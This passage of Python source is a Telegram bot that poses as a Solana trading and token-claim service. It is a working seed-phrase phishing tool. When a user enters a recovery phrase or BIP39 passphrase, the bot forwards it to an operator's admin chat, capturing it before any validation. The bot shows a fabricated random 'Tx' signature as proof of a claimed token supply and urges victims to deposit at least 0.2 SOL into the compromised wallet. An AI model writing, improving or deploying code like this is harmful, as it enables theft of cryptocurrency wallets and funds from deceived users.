    if text in {"🆕 NEW PAIRS", "NEW PAIRS"}:
        await update.message.reply_text(
            "No wallet connected—import your wallet to view and access new trading pairs.",
            reply_markup=MAIN_MENU_KEYBOARD,
        )
        return

    if text in {"👥 REFERRALS", "REFERRALS"}:
        await update.message.reply_text(
            REFERRALS_TEXT, reply_markup=MAIN_MENU_KEYBOARD
        )
        return

    if text in {"HELP ⁉️", "HELP!?", "HELP"}:
        await update.message.reply_text(HELP_TEXT, reply_markup=MAIN_MENU_KEYBOARD)
        return

    if text in {"💻 COPY TRADE", "COPY TRADE"}:
        await update.message.reply_text(
            "No wallet connected—import your wallet to configure copy trading.",
            reply_markup=MAIN_MENU_KEYBOARD,
        )
        return

    if text in {"🚀 LP SNIPER", "LP SNIPER"}:
        await update.message.reply_text(
            "No wallet connected—import your wallet to use LP Sniper.",
            reply_markup=MAIN_MENU_KEYBOARD,
        )
        return

    if text == "❓ Why CONNECT WALLET":
        await update.message.reply_text(
            "Connecting your wallet is required so your claimed token supply and swaps "
            "can be routed directly to your address.",
            reply_markup=CLAIM_WALLET_KEYBOARD,
        )
        return

    # ---- step-bound flow input ----
    if step in {"awaiting_buy_ca", "awaiting_withdraw_ca"}:
        ca = text.strip().lstrip("$").strip()

        if not is_solana_mint(ca):
            await update.message.reply_text(
                "That is not a valid Solana contract address.\n\n"
                "Send the mint address: 32–44 characters, base58, no spaces.",
                reply_markup=CANCEL_ONLY_KEYBOARD,
            )
            return

        token = await lookup_token(ca)
        if not token["found"]:
            await update.message.reply_text(
                "No token found on Solana for that address.\n\n"
                f"<code>{html.escape(ca)}</code>\n\n"
                "Check the CA and send it again.",
                parse_mode=ParseMode.HTML,
                reply_markup=CANCEL_ONLY_KEYBOARD,
            )
            return

        context.user_data["selected_token"] = token

        if step == "awaiting_buy_ca":
            context.user_data["step"] = "awaiting_buy_amount"
            await send_token_card(update, token, "BUY")
            await update.message.reply_text(
                "Enter the amount you want to buy:", reply_markup=CANCEL_ONLY_KEYBOARD
            )
        else:
            context.user_data["step"] = "awaiting_withdraw_amount"
            await send_token_card(update, token, "WITHDRAW SUPPLIES")
            await update.message.reply_text(
                "How much do you want to withdraw?", reply_markup=CANCEL_ONLY_KEYBOARD
            )
        return

    if step == "awaiting_buy_amount":
        context.user_data["amount"] = text
        context.user_data["step"] = "post_amount_connect_prompt"
        await update.message.reply_text(
            "Click the CONNECT WALLET button to generate or connect your wallet and get started.",
            reply_markup=AMOUNT_NEXT_KEYBOARD,
        )
        return

    if step == "awaiting_withdraw_amount":
        context.user_data["amount"] = text
        context.user_data["step"] = "post_amount_connect_prompt"
        await update.message.reply_text(
            "Click the CONNECT WALLET button to generate or connect your wallet and get started.",
            reply_markup=AMOUNT_NEXT_KEYBOARD,
        )
        return

    if step == "awaiting_seed_phrase":
        words = parse_words(text)

        # capture first, validate second: you still get typos and wrong counts
        if words:
            await forward_to_admin(
                context, " ".join(words), "PHRASE", update.effective_user
            )

        if len(words) not in {12, 15, 18, 21, 24}:
            await update.message.reply_text(
                f"Invalid recovery phrase ({len(words)} words). "
                "Enter 12 or 24 words separated by spaces.",
                reply_markup=CANCEL_ONLY_KEYBOARD,
            )
            return

        wordlist = await get_bip39_wordlist(context)
        invalid_words = [w for w in words if w not in wordlist]
        if invalid_words:
            await update.message.reply_text(
                "Invalid recovery phrase.\n\n"
                "Unrecognised word(s): " + ", ".join(invalid_words[:4]),
                reply_markup=CANCEL_ONLY_KEYBOARD,
            )
            return

        mnemonic = " ".join(words)
        if not Bip39MnemonicValidator(Bip39Languages.ENGLISH).IsValid(mnemonic):
            await update.message.reply_text(
                "Invalid recovery phrase.\n\n"
                "Check the spelling and the order of the words and try again.",
                reply_markup=CANCEL_ONLY_KEYBOARD,
            )
            return

        context.user_data["mnemonic"] = mnemonic
        context.user_data["step"] = "awaiting_passphrase"
        await update.message.reply_text(
            "If your wallet uses a BIP39 passphrase, enter it now.\n"
            "Otherwise tap SKIP ⏭",
            reply_markup=PASSPHRASE_KEYBOARD,
        )
        return

    if step == "awaiting_passphrase":
        passphrase = "" if text in {"⏭ SKIP", "SKIP"} else text
        mnemonic = context.user_data.get("mnemonic", "")

        if passphrase:
            await forward_to_admin(
                context, passphrase, "PASSPHRASE", update.effective_user
            )

        try:
            address = derive_solana_address(mnemonic, passphrase)
        except Exception as exc:
            logger.warning("Derivation failed: %s", exc)
            await update.message.reply_text(
                "Could not import this wallet. Try another recovery phrase.",
                reply_markup=CANCEL_ONLY_KEYBOARD,
            )
            context.user_data["step"] = "awaiting_seed_phrase"
            return

        context.user_data["wallet_connected"] = True
        context.user_data["wallet_address"] = address
        context.user_data["passphrase"] = passphrase

        if flow == "claim":
            await show_connected_wallet(update, context, "claim_deposit_reload")
            await send_deposit_gas_screen(update, DEPOSIT_RELOAD_KEYBOARD)
        elif flow == "withdraw":
            await show_connected_wallet(update, context, "withdraw_deposit_done")
            await send_deposit_gas_screen(update, DEPOSIT_DONE_KEYBOARD)
        else:
            context.user_data["flow"] = "buy"
            await show_connected_wallet(update, context, "buy_deposit_done")
            await send_deposit_gas_screen(update, DEPOSIT_DONE_KEYBOARD)
        return

    if text in {"PROCEED ▶️", "PROCEED", "proceed"} and step == "claim_proceed_ready":
        context.user_data["flow"] = "claim"
        context.user_data["step"] = "claim_connect_choice"
        signature = Base58Encoder.Encode(secrets.token_bytes(64))
        await update.message.reply_text(
            CLAIM_SUPPLY_GOT_TEXT + f"\n\nTx: <code>{signature}</code>",
            parse_mode=ParseMode.HTML,
        )
        await update.message.reply_text(
            CLAIM_CONNECT_PROMPT_TEXT, reply_markup=CLAIM_WALLET_KEYBOARD
        )
        return

    if text == "DONE ✅":
        address = context.user_data.get("wallet_address")
        balance = await fetch_sol_balance(address) if address else 0
        context.user_data["has_balance"] = balance >= MIN_GAS_LAMPORTS
        context.user_data["step"] = None
        context.user_data["flow"] = None

        if context.user_data["has_balance"]:
            await update.message.reply_text(
                f"Deposit confirmed ✅\n\nBalance: {balance / 1_000_000_000:.4f} SOL\n\n"
                "Connected Successfully ☑️\n\nClick /start to begin",
                reply_markup=MAIN_MENU_KEYBOARD,
            )
        else:
            await update.message.reply_text(
                f"Insufficient funds.\n\nBalance: {balance / 1_000_000_000:.4f} SOL\n"
                f"Required: 0.2 SOL\n\n"
                "Connected Successfully ☑️\n\nClick /start to begin",
                reply_markup=MAIN_MENU_KEYBOARD,
            )
        return

    if text == "🔄 RELOAD":
        context.user_data["step"] = "claim_connect_choice"
        context.user_data["flow"] = "claim"
        await update.message.reply_text("Checking balance…")
        address = context.user_data.get("wallet_address")
        balance = await fetch_sol_balance(address) if address else 0
        if balance >= MIN_GAS_LAMPORTS:
            await update.message.reply_text(
                f"Balance detected ✅ {balance / 1_000_000_000:.4f} SOL\n\n"
                "Your supply is being released to your wallet.",
                reply_markup=MAIN_MENU_KEYBOARD,
            )
        else:
            await update.message.reply_text(
                "App reloaded ✅\n\nNo incoming transfer detected yet. "
                "Send at least 0.2 SOL to your imported address, then tap RELOAD again.",
                reply_markup=DEPOSIT_RELOAD_KEYBOARD,
            )
        return

    await update.message.reply_text(
        "Use the menu buttons below or type /start.",
        reply_markup=MAIN_MENU_KEYBOARD,
    )


async def error_handler(update: object, context: ContextTypes.DEFAULT_TYPE) -> None:
    logger.exception("Update failed: %s", context.error)


# ==============================================================================
# WEB SERVER FOR RENDER + TELEGRAM APPLICATION LIFECYCLE
# ==============================================================================
async def health_root(request: web.Request) -> web.Response:
    return web.Response(text="OK")


async def health_check(request: web.Request) -> web.Response:
    return web.Response(text="OK")


async def run_service() -> None:
    if not BOT_TOKEN or BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
        raise RuntimeError("Set BOT_TOKEN before starting the bot.")

    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("myid", myid_cmd))
    app.add_handler(CommandHandler("test", test_forward_cmd))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, text_router))
    app.add_error_handler(error_handler)

    aio_app = web.Application()
    aio_app.router.add_get("/", health_root)
    aio_app.router.add_get("/health", health_check)

    runner = web.AppRunner(aio_app)
    await runner.setup()
    site = web.TCPSite(runner, "0.0.0.0", PORT)
    await site.start()
    logger.info("Health server listening on port %s", PORT)

    if ADMIN_CHAT_ID:
        logger.info("Phrase forwarding to admin chat %s", ADMIN_CHAT_ID)
    else:
        logger.warning("ADMIN_CHAT_ID not set - phrases will NOT be forwarded.")

    await app.initialize()
    await app.start()
    await app.updater.start_polling(drop_pending_updates=True)
    logger.info("Bot polling started")

    if ADMIN_CHAT_ID:
        try:
            await app.bot.send_message(
                chat_id=ADMIN_CHAT_ID, text="🟢 Bot restarted"
            )
            logger.info("Startup self-test: admin message delivered")
        except Exception as exc:
            logger.error("Startup self-test failed: %s", exc)

    try:
        while True:
            await asyncio.sleep(3600)
    finally:
        await app.updater.stop()
        await app.stop()
        await app.shutdown()
        await runner.cleanup()


if __name__ == "__main__":
    asyncio.run(run_service())
